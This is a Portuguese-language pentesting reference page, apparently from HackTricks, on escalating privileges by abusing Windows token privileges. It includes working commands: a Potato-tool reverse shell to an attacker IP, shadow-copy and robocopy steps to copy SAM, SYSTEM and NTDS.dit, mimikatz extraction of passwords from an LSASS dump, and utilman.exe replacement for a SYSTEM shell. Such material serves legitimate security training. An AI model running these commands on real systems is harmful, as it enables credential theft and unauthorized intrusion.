# <span class="translation-source-anchor" id="abusing-tokens"></span>Abuso de tokens

{{#include ../../banners/hacktricks-training.md}}

## Tokens

Se **não sabe o que são Tokens de Acesso do Windows** , leia esta página antes de continuar:


{{#ref}}
access-tokens.md
{{#endref}}

**Talvez consiga escalar privilégios abusando de tokens que já possui.**

### SeImpersonatePrivilege

Este privilégio permite que um processo represente (mas não crie) um token quando consegue obter um identificador para esse token. É possível adquirir um token privilegiado de um serviço do Windows (DCOM), induzindo-o a realizar autenticação NTLM contra um exploit, permitindo, em seguida, a execução de um processo com privilégios SYSTEM.<sup>[[2]](#references)</sup> Esse primitivo pode ser explorado usando ferramentas como [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (que requer que o WinRM esteja desativado), [SweetPotato](https://github.com/CCob/SweetPotato) e [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Um aplicativo Web acessível apenas por loopback pode ser uma pista distinta de coerção, se um usuário local puder acessar um endpoint autenticado que faça uma solicitação a uma URL escolhida pelo solicitante com uma identidade mais privilegiada. Analise a autorização do endpoint e as restrições de URL, a identidade efetiva do cliente de saída e seu comportamento de autenticação, e se esse cliente consegue acessar um listener controlado pelo usuário com menos privilégios. A presença de `SeImpersonatePrivilege` habilitado, de um listener IIS ou de um parâmetro de busca de URL, por si só, não comprova a existência de um token privilegiado nem de um caminho de escalada. Mantenha esta análise passiva; não envie solicitações de coerção durante a enumeração. Consulte a documentação da Microsoft sobre [representação do cliente](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) e [identidade do pool de aplicativos do IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Notas modernas para operadores:

- **JuicyPotato é legado**: no Windows 10 1809+/Server 2019+, prefira **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, ou **PrintSpoofer** , dependendo de qual superfície RPC/COM ainda está acessível.
- Se você comprometeu um serviço executado como **`LOCAL SERVICE`** ou **`NETWORK SERVICE`** e `whoami /priv` mostra um **token filtrado** sem `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, recupere primeiro o **conjunto padrão de privilégios** da conta (por exemplo, com **FullPowers**) e, em seguida, tente novamente a família Potato.<sup>[[3]](#references)</sup>
- Algumas versões derivadas mais recentes são mais práticas para operadores do que as ferramentas originais. Por exemplo, **SigmaPotato** adiciona execução por reflexão/em memória e compatibilidade com versões modernas do Windows, enquanto **PrintNotifyPotato** abusa do serviço COM PrintNotify e costuma ser útil quando o caminho clássico do Spooler está desativado.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

É muito semelhante a **SeImpersonatePrivilege**; usa o **mesmo método** para obter um token privilegiado.\
Em seguida, esse privilégio permite **atribuir um token primário** a um processo novo/suspenso. Com o token de representação privilegiado, você pode derivar um token primário (DuplicateTokenEx).\
Com o token, você pode criar um **novo processo** com 'CreateProcessAsUser' ou criar um processo suspenso e **definir o token** (em geral, não é possível modificar o token primário de um processo em execução).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Se você tiver habilitado esse token, poderá usar **KERB_S4U_LOGON** para obter um **token de representação** para qualquer outro usuário sem conhecer as credenciais, **adicionar um grupo arbitrário** (administradores) ao token, definir o **nível de integridade** do token como "**médio**" e atribuir esse token à **thread atual** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Com esse privilégio, o sistema concede controle de **acesso de leitura a todos os arquivos** (limitado a operações de leitura). Ele é usado para **ler os hashes de senha das contas de Administrador local** no registro. Depois disso, ferramentas como "**psexec**" ou "**wmiexec**" podem ser usadas com o hash (técnica Pass-the-Hash). No entanto, essa técnica falha em duas situações: quando a conta de Administrador local está desabilitada ou quando há uma política que remove os direitos administrativos dos Administradores locais que se conectam remotamente.<sup>[[2]](#references)</sup>\
Na prática, o fluxo de trabalho integrado mais confiável costuma ser **VSS + `robocopy /b`**: criar/expor uma cópia de sombra e, em seguida, copiar `SAM`/`SYSTEM` ou `NTDS.dit` no **modo de backup**, contornando as ACLs dos arquivos.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Você pode **abusar desse privilégio** com:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- seguindo **IppSec** em [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Ou, conforme explicado na seção **escalonamento de privilégios com Backup Operators** de:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Este privilégio concede permissão de **acesso de gravação** a qualquer arquivo do sistema, independentemente da Lista de Controle de Acesso (ACL) do arquivo. Ele abre inúmeras possibilidades de escalonamento, incluindo a capacidade de **modificar serviços**, realizar DLL Hijacking e definir **depuradores** por meio das Opções de Execução de Arquivos de Imagem, entre várias outras técnicas.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege é uma permissão poderosa, especialmente útil quando um usuário consegue representar tokens, mas também na ausência de SeImpersonatePrivilege. Essa capacidade depende da possibilidade de representar um token que corresponda ao mesmo usuário e cujo nível de integridade não exceda o do processo atual.<sup>[[2]](#references)</sup>

**Pontos principais:**

- **Representação sem SeImpersonatePrivilege:** é possível usar SeCreateTokenPrivilege para elevar privilégios (EoP) representando tokens em condições específicas.
- **Condições para a representação de tokens:** para que a representação seja bem-sucedida, o token de destino deve pertencer ao mesmo usuário e ter um nível de integridade menor ou igual ao nível de integridade do processo que tenta representá-lo.
- **Criação e modificação de tokens de representação:** os usuários podem criar um token de representação e aprimorá-lo adicionando o SID (Identificador de Segurança) de um grupo privilegiado.

### SeLoadDriverPrivilege

Esse privilégio permite que um processo **carregue e descarregue drivers de dispositivo** criando uma entrada no registro com valores específicos para `ImagePath` e `Type`. Como o acesso direto de gravação a `HKLM` (HKEY_LOCAL_MACHINE) é restrito, `HKCU` (HKEY_CURRENT_USER) pode ser usado. No entanto, é necessário um caminho específico para que o kernel reconheça a entrada `HKCU` como uma configuração de driver.<sup>[[2]](#references)</sup>

O uso ofensivo moderno geralmente é **BYOVD** (traga seu próprio driver vulnerável): carregar um driver de kernel **assinado, mas vulnerável** e depois usar seus IOCTLs para desativar proteções ou obter execução de código no kernel. Tenha em mente que, em versões recentes do Windows 11/Server, a **lista de bloqueio de drivers vulneráveis da Microsoft** e/ou o **HVCI/Integridade da memória** costumam interromper cadeias públicas antigas; por isso, exemplos clássicos no estilo `szkg64.sys` já não são universalmente confiáveis.

Este caminho é `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, onde `<RID>` é o Identificador Relativo do usuário atual. Dentro de `HKCU`, é preciso criar todo esse caminho e definir dois valores:<sup>[[2]](#references)</sup>

- `ImagePath`, que é o caminho para o binário a ser executado
- `Type`, com o valor `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Etapas a seguir:**

1. Acesse `HKCU` em vez de `HKLM`, devido às restrições de acesso de gravação.
2. Crie o caminho `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` em `HKCU`, onde `<RID>` representa o Identificador Relativo do usuário atual.
3. Defina `ImagePath` como o caminho de execução do binário.
4. Defina `Type` como `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Mais maneiras de abusar desse privilégio em [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

É semelhante a **SeRestorePrivilege**. Sua função principal permite que um processo **assuma a propriedade de um objeto**, contornando a necessidade de acesso discricionário explícito por meio da concessão de direitos de acesso WRITE_OWNER. O processo consiste em primeiro obter a propriedade da chave do Registro pretendida para fins de gravação e, em seguida, alterar a DACL para habilitar operações de gravação.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Esse privilégio permite **depurar outros processos**, inclusive ler e gravar na memória. Com esse privilégio, podem ser empregadas várias estratégias de injeção de memória capazes de escapar da maioria das soluções antivírus e de prevenção contra intrusões no host.<sup>[[2]](#references)</sup>

No Windows moderno, lembre-se de que `SeDebugPrivilege` geralmente basta para abrir **processos SYSTEM não protegidos** e duplicar seus tokens, mas **não** garante que você possa acessar o **LSASS**. Se **RunAsPPL / Proteção LSA** estiver habilitado, processos não protegidos não poderão ler nem injetar código no LSASS, mesmo que `SeDebugPrivilege` esteja presente. Nesse caso, roube um token de outro processo SYSTEM não PPL ou encadeie com um desvio de PPL/BYOVD, em vez de presumir que `procdump` funcionará. Para ver um exemplo completo de cópia de token usando `SeDebugPrivilege` + `SeImpersonatePrivilege`, consulte [esta página](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Despejar a memória

Você pode usar o [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) do [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) para **capturar a memória de um processo**. Especificamente, isso pode se aplicar ao processo **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , responsável por armazenar as credenciais do usuário depois que ele entra com sucesso em um sistema.

Você pode então carregar esse despejo no mimikatz para obter senhas:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Um despejo legível do LSASS salvo anteriormente pode estar disponível mesmo que a conta atual não tenha permissão para capturar o processo protegido em execução. Trate um arquivo de despejo ou um arquivo compactado com nome semelhante apenas como uma pista: verifique o acesso e o conteúdo e, em seguida, avalie se alguma credencial recuperada ainda é válida e concede acesso a um contexto com privilégios mais elevados. Os nomes dos arquivos, por si só, não provam que um arquivo compactado contenha um despejo nem que as credenciais possam ser reutilizadas.

#### RCE

Se quiser obter um shell `NT SYSTEM`, você pode usar:

- [**Exploit do SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC do SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (script do PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Esse direito (Executar tarefas de manutenção de volume) pode permitir operações privilegiadas em volumes, mas não garante, por si só, um identificador de acesso legível ao volume bruto nem acesso arbitrário a arquivos. As ACLs do dispositivo, o estado do token, a versão do Windows e a operação solicitada ainda são relevantes. Uma operação de controle de volume permitida pode, em vez disso, alterar as ACLs do sistema de arquivos; essa é uma ação que modifica o sistema e pode afetar todo o volume. Em um host de CA, o abuso de certificados também exige acesso a material utilizável da chave privada, e os arquivos protegidos por EFS ainda exigem uma chave de descriptografia ou recuperação autorizada. Consulte os pré-requisitos detalhados abaixo.<sup>[[5]](#references)</sup>

Consulte as técnicas detalhadas e as medidas de mitigação:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Verificar privilégios

```
whoami /priv
```

Os **tokens que aparecem como Desabilitados** geralmente podem ser habilitados; portanto, muitas vezes é possível abusar tanto dos privilégios _Habilitados_ quanto dos _Desabilitados_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Habilitar todos os tokens

Se você tiver privilégios desabilitados, poderá usar o script [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) para habilitar todos os tokens:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Ou o **script** incorporado nesta [**publicação**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Tabela

Folha de referência completa de privilégios de token em [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); o resumo abaixo listará apenas formas diretas de explorar o privilégio para obter uma sessão de administrador ou ler arquivos confidenciais.<sup>[[1]](#references)</sup>

| Privilégio                  | Impacto      | Ferramenta                    | Caminho de execução                                                                                                                                                                                                                                                                                                                                     | Observações                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrador**_ | Ferramenta de terceiros          | _“Isso permitiria que um usuário personificasse tokens e escalasse privilégios para NT SYSTEM usando ferramentas como potato.exe, rottenpotato.exe e juicypotato.exe”_                                                                                                                                                                                                      | Obrigado, [Aurélien Chalot](https://twitter.com/Defte_), pela atualização. Em breve tentarei reformular para ficar mais parecido com uma receita.                                                                                                                                                                                         |
| **`SeBackup`**             | **Ameaça**  | _**Comandos integrados**_ | Leia arquivos confidenciais com `robocopy /b` ou utilitários de cópia específicos compatíveis com SeBackup.                                                                                                                                                                                                                                                                 | <p>- Ótimo para `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` e, às vezes, `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` é prático, mas cmdlets/APIs específicos do SeBackup costumam ser mais flexíveis para arquivos bloqueados/abertos.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrador**_ | Ferramenta de terceiros          | Crie um token arbitrário, incluindo direitos de administrador local, com `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrador**_ | **PowerShell**          | Duplique um token SYSTEM **não PPL** ou despeje a memória de um processo não protegido.                                                                                                                                                                                                                                                                 | <p>O despejo de LSASS costuma ser bloqueado se RunAsPPL/Proteção LSA estiver habilitado.</p><p>Script disponível em [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrador**_ | Ferramenta de terceiros          | Use a **família Potato** / personificação por named pipe para iniciar um processo como SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` etc.).                                                                                                                                                                                    | <p>Mais prático em contas de serviço, como IIS APPPOOL, MSSQL, tarefas agendadas ou qualquer contexto que já tenha `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrador**_ | Ferramenta de terceiros          | <p>1. Carregue um driver de kernel assinado, mas vulnerável (BYOVD)<br>2. Use os IOCTLs do driver para obter acesso de leitura/gravação ao kernel, desativar ferramentas de segurança ou elevar privilégios para SYSTEM<br><br>Como alternativa, o privilégio pode ser usado para descarregar drivers relacionados à segurança com o comando integrado `fltMC`, por exemplo, `fltMC sysmondrv`</p>                     | <p>Drivers públicos mais antigos, como `szkg64.sys`, são cada vez mais bloqueados nas versões modernas do Windows pela lista de bloqueio de drivers vulneráveis / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrador**_ | **PowerShell**          | <p>1. Inicie o PowerShell/ISE com o privilégio SeRestore presente.<br>2. Ative o privilégio com <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Renomeie utilman.exe para utilman.old<br>4. Renomeie cmd.exe para utilman.exe<br>5. Bloqueie o console e pressione Win+U</p> | <p>O ataque pode ser detectado por alguns softwares antivírus.</p><p>Um método alternativo consiste em substituir binários de serviços armazenados em "Program Files" usando o mesmo privilégio</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrador**_ | _**Comandos integrados**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Renomeie cmd.exe para utilman.exe<br>4. Bloqueie o console e pressione Win+U</p>                                                                                                                                       | <p>O ataque pode ser detectado por alguns softwares antivírus.</p><p>Um método alternativo consiste em substituir binários de serviços armazenados em "Program Files" usando o mesmo privilégio.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrador**_ | Ferramenta de terceiros          | <p>Manipule os tokens para incluir direitos de administrador local. Pode exigir SeImpersonate.</p><p>A confirmar.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [gtworek/Priv2Admin - caminhos de exploração dos privilégios do Windows até administrador](https://github.com/gtworek/Priv2Admin)
- [2] [Abusando dos privilégios de token para LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Devolva-me meus privilégios! Por favor?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (o modo de backup `/b` ignora as verificações de ACL de arquivos/pastas)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Executar tarefas de manutenção de volume (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → exfiltração da chave da CA → certificado dourado)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
